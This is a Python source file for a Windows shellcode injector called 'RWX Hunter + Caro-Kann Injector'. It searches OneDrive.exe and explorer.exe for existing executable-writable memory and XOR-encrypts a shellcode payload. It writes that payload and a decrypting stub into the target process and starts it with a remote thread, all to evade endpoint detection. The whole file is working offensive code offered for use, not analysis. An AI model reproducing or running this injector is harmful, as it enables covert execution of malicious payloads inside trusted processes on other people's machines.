#!/usr/bin/env python3
"""
RWX Hunter + Caro-Kann Injector

Combines RWX hunting with Caro-Kann encryption for large payloads:
1. Find existing RWX region (small, e.g., 64KB in OneDrive)
2. Allocate RW memory for encrypted payload (large, e.g., 739KB)
3. Write Caro-Kann stub to RWX region
4. Stub decrypts and executes full payload

Usage: python rwx_injector_caro.py <shellcode.bin>
"""

import ctypes
from ctypes import wintypes
import sys
import os
import struct
import random

# Windows constants
PROCESS_ALL_ACCESS = 0x1F0FFF
PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_READ = 0x0010
PROCESS_VM_WRITE = 0x0020
PROCESS_VM_OPERATION = 0x0008
MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PAGE_READWRITE = 0x04
PAGE_EXECUTE_READWRITE = 0x40
TH32CS_SNAPPROCESS = 0x00000002

# Windows structures
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize", wintypes.DWORD),
        ("cntUsage", wintypes.DWORD),
        ("th32ProcessID", wintypes.DWORD),
        ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID", wintypes.DWORD),
        ("cntThreads", wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase", wintypes.LONG),
        ("dwFlags", wintypes.DWORD),
        ("szExeFile", ctypes.c_char * 260)
    ]

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress", ctypes.c_void_p),
        ("AllocationBase", ctypes.c_void_p),
        ("AllocationProtect", wintypes.DWORD),
        ("RegionSize", ctypes.c_size_t),
        ("State", wintypes.DWORD),
        ("Protect", wintypes.DWORD),
        ("Type", wintypes.DWORD)
    ]

kernel32 = ctypes.windll.kernel32

def xor_encrypt(data, key):
    """XOR encrypt data with 32-bit key"""
    encrypted = bytearray(len(data))
    for i in range(len(data)):
        key_byte = (key >> ((i % 4) * 8)) & 0xFF
        encrypted[i] = data[i] ^ key_byte
    return bytes(encrypted)

def find_target_process(target_names):
    """Find first target process"""
    h_snapshot = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if h_snapshot == -1:
        return None, None, None

    pe32 = PROCESSENTRY32()
    pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)

    if not kernel32.Process32First(h_snapshot, ctypes.byref(pe32)):
        kernel32.CloseHandle(h_snapshot)
        return None, None, None

    while True:
        pid = pe32.th32ProcessID
        process_name = pe32.szExeFile.decode('utf-8', errors='ignore')

        if any(target.lower() in process_name.lower() for target in target_names):
            h_process = kernel32.OpenProcess(
                PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                False, pid
            )
            if h_process:
                kernel32.CloseHandle(h_snapshot)
                return pid, process_name, h_process

        if not kernel32.Process32Next(h_snapshot, ctypes.byref(pe32)):
            break

    kernel32.CloseHandle(h_snapshot)
    return None, None, None

def find_injectable_rwx(h_process, min_size=4096):
    """Find injectable RWX memory region"""
    address = 0
    max_address = 0x7FFFFFFFFFFF

    while address < max_address:
        mbi = MEMORY_BASIC_INFORMATION()
        size = kernel32.VirtualQueryEx(h_process, ctypes.c_void_p(address),
                                       ctypes.byref(mbi), ctypes.sizeof(mbi))

        if size == 0 or mbi.RegionSize == 0:
            break

        if (mbi.State == MEM_COMMIT and
            mbi.Protect == PAGE_EXECUTE_READWRITE and
            mbi.BaseAddress and
            mbi.RegionSize >= min_size):

            sample_size = min(256, mbi.RegionSize)
            buffer = ctypes.create_string_buffer(sample_size)
            bytes_read = ctypes.c_size_t()

            if kernel32.ReadProcessMemory(h_process, ctypes.c_void_p(mbi.BaseAddress),
                                         buffer, sample_size, ctypes.byref(bytes_read)):
                data = bytes(buffer[:bytes_read.value])
                zero_count = data.count(0)
                zero_percent = (zero_count / len(data)) * 100

                if zero_percent > 80:
                    return mbi.BaseAddress, mbi.RegionSize, zero_percent

        if mbi.BaseAddress:
            address = mbi.BaseAddress + mbi.RegionSize
        else:
            address += mbi.RegionSize

        if address == 0:
            break

    return None, None, None

def patch_caro_stub(stub, shellcode_addr, shellcode_size, xor_key):
    """Patch Caro-Kann stub eggs"""
    stub = bytearray(stub)

    # Egg 1: 0x88 x 6 = shellcode address (8 bytes)
    for i in range(len(stub) - 5):
        if (stub[i] == 0x88 and stub[i+1] == 0x88 and stub[i+2] == 0x88 and
            stub[i+3] == 0x88 and stub[i+4] == 0x88 and stub[i+5] == 0x88):
            struct.pack_into('<Q', stub, i, shellcode_addr)
            print(f"[+] Patched Egg 1 (shellcode addr) at offset {i}")
            break

    # Egg 2: 0x49 0xBA 0x00... (jump address - 8 bytes at offset +2)
    for i in range(len(stub) - 12):
        if (stub[i] == 0x49 and stub[i+1] == 0xBA and
            stub[i+2] == 0x00 and stub[i+3] == 0x00 and
            stub[i+10] == 0x41 and stub[i+11] == 0xFF and stub[i+12] == 0xE2):
            struct.pack_into('<Q', stub, i+2, shellcode_addr)
            print(f"[+] Patched Egg 2 (jump addr) at offset {i+2}")
            break

    # Egg 3: 0xDE 0xAD 0x10 0xAF = shellcode size (4 bytes DWORD)
    for i in range(len(stub) - 3):
        if (stub[i] == 0xDE and stub[i+1] == 0xAD and
            stub[i+2] == 0x10 and stub[i+3] == 0xAF):
            struct.pack_into('<I', stub, i, shellcode_size)
            print(f"[+] Patched Egg 3 (shellcode size) at offset {i}")
            break

    # Egg 4: 0x14 0xFF 0x13 0xDE = XOR key (4 bytes DWORD)
    for i in range(len(stub) - 3):
        if (stub[i] == 0x14 and stub[i+1] == 0xFF and
            stub[i+2] == 0x13 and stub[i+3] == 0xDE):
            struct.pack_into('<I', stub, i, xor_key)
            print(f"[+] Patched Egg 4 (XOR key) at offset {i}: 0x{xor_key:08X}")
            break

    return bytes(stub)

def main():
    print("=" * 70)
    print("       RWX Hunter + Caro-Kann Injector")
    print("=" * 70)
    print()

    if len(sys.argv) != 2:
        print("Usage: python rwx_injector_caro.py <shellcode.bin>")
        print()
        print("Example: python rwx_injector_caro.py loader.bin")
        return 1

    shellcode_path = sys.argv[1]
    stub_path = "decryptprotect.bin"

    # Load shellcode
    if not os.path.exists(shellcode_path):
        print(f"[!] Error: Shellcode file not found: {shellcode_path}")
        return 1

    with open(shellcode_path, 'rb') as f:
        shellcode = f.read()

    print(f"[+] Loaded shellcode: {len(shellcode)} bytes")

    # Load Caro-Kann stub
    if not os.path.exists(stub_path):
        print(f"[!] Error: Caro-Kann stub not found: {stub_path}")
        return 1

    with open(stub_path, 'rb') as f:
        stub = f.read()

    print(f"[+] Loaded Caro-Kann stub: {len(stub)} bytes")
    print()

    # Generate XOR key
    xor_key = random.randint(0x10000000, 0xFFFFFFFF)
    print(f"[*] XOR key: 0x{xor_key:08X}")

    # Encrypt shellcode
    encrypted_shellcode = xor_encrypt(shellcode, xor_key)
    print(f"[+] Encrypted shellcode: {len(encrypted_shellcode)} bytes")
    print()

    # Find target process (OneDrive preferred for non-sandboxed)
    targets = ['OneDrive.exe', 'explorer.exe']

    print("[*] Searching for non-sandboxed target processes:")
    for target in targets:
        print(f"    - {target}")
    print()

    # Check all targets for suitable RWX
    best_match = None

    h_snapshot = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if h_snapshot == -1:
        print("[!] Failed to enumerate processes")
        return 1

    pe32 = PROCESSENTRY32()
    pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)

    if kernel32.Process32First(h_snapshot, ctypes.byref(pe32)):
        while True:
            pid = pe32.th32ProcessID
            process_name = pe32.szExeFile.decode('utf-8', errors='ignore')

            if any(target.lower() in process_name.lower() for target in targets):
                h_process = kernel32.OpenProcess(
                    PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                    False, pid
                )

                if h_process:
                    rwx_address, rwx_size, zero_percent = find_injectable_rwx(h_process, len(stub))

                    if rwx_address:
                        print(f"[+] {process_name} (PID: {pid}) - RWX: {rwx_size} bytes")
                        if not best_match:
                            best_match = (pid, process_name, h_process, rwx_address, rwx_size, zero_percent)
                        else:
                            kernel32.CloseHandle(h_process)
                    else:
                        print(f"[-] {process_name} (PID: {pid}) - No suitable RWX")
                        kernel32.CloseHandle(h_process)

            if not kernel32.Process32Next(h_snapshot, ctypes.byref(pe32)):
                break

    kernel32.CloseHandle(h_snapshot)

    if not best_match:
        print("[!] No process with suitable RWX region found")
        return 1

    pid, process_name, h_process, rwx_address, rwx_size, zero_percent = best_match

    print()
    print(f"[+] Selected target: {process_name} (PID: {pid})")
    print()

    print(f"[+] Found RWX region:")
    print(f"    Address: 0x{rwx_address:016X}")
    print(f"    Size: {rwx_size} bytes")
    print(f"    Empty: {zero_percent:.1f}%")
    print()

    # Allocate RW memory for encrypted shellcode
    print(f"[*] Allocating RW memory for encrypted payload ({len(encrypted_shellcode)} bytes)...")

    # Use POINTER to get proper unsigned address
    kernel32.VirtualAllocEx.restype = ctypes.c_void_p
    shellcode_addr = kernel32.VirtualAllocEx(
        h_process,
        None,
        len(encrypted_shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE  # RW, not RWX!
    )

    if not shellcode_addr:
        print(f"[!] VirtualAllocEx failed: {kernel32.GetLastError()}")
        kernel32.CloseHandle(h_process)
        return 1

    # Convert to proper unsigned address
    shellcode_addr = ctypes.cast(shellcode_addr, ctypes.c_void_p).value
    if shellcode_addr is None or shellcode_addr == 0:
        print(f"[!] VirtualAllocEx returned NULL")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Allocated RW memory at: 0x{shellcode_addr:016X}")
    print()

    # Write encrypted shellcode to RW memory
    print("[*] Writing encrypted shellcode to RW memory...")

    bytes_written = ctypes.c_size_t()
    if not kernel32.WriteProcessMemory(h_process, ctypes.c_void_p(shellcode_addr),
                                       encrypted_shellcode, len(encrypted_shellcode),
                                       ctypes.byref(bytes_written)):
        print(f"[!] WriteProcessMemory failed: {kernel32.GetLastError()}")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Wrote {bytes_written.value} bytes of encrypted shellcode")
    print()

    # Patch Caro-Kann stub
    print("[*] Patching Caro-Kann stub eggs...")
    patched_stub = patch_caro_stub(stub, shellcode_addr, len(shellcode), xor_key)
    print()

    # Write stub to RWX region
    print("[*] Writing Caro-Kann stub to RWX region...")

    if not kernel32.WriteProcessMemory(h_process, ctypes.c_void_p(rwx_address),
                                       patched_stub, len(patched_stub),
                                       ctypes.byref(bytes_written)):
        print(f"[!] WriteProcessMemory failed: {kernel32.GetLastError()}")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Wrote {bytes_written.value} bytes of stub to RWX region")
    print()

    # Create remote thread at stub address
    print("[*] Creating remote thread at Caro-Kann stub...")

    thread_id = wintypes.DWORD()
    h_thread = kernel32.CreateRemoteThread(
        h_process,
        None,
        0,
        ctypes.c_void_p(rwx_address),
        None,
        0,
        ctypes.byref(thread_id)
    )

    if not h_thread:
        print(f"[!] CreateRemoteThread failed: {kernel32.GetLastError()}")
        kernel32.CloseHandle(h_process)
        return 1

    print(f"[+] Remote thread created: TID {thread_id.value}")
    print()

    # Success
    print("=" * 70)
    print("CARO-KANN INJECTION SUCCESSFUL")
    print("=" * 70)
    print(f"Target: {process_name} (PID: {pid})")
    print(f"RWX Region: 0x{rwx_address:016X} ({rwx_size} bytes)")
    print(f"RW Memory: 0x{shellcode_addr:016X} ({len(encrypted_shellcode)} bytes)")
    print(f"Stub Size: {len(stub)} bytes")
    print(f"Encrypted Payload: {len(encrypted_shellcode)} bytes")
    print(f"XOR Key: 0x{xor_key:08X}")
    print()
    print("[+] Stub will sleep, decrypt payload, and execute")
    print("[*] No NEW RWX allocation (used existing RWX)")
    print("[*] Payload encrypted until execution")
    print("[*] Works with small RWX regions (OneDrive 64KB)")

    kernel32.CloseHandle(h_thread)
    kernel32.CloseHandle(h_process)
    return 0

if __name__ == "__main__":
    sys.exit(main())
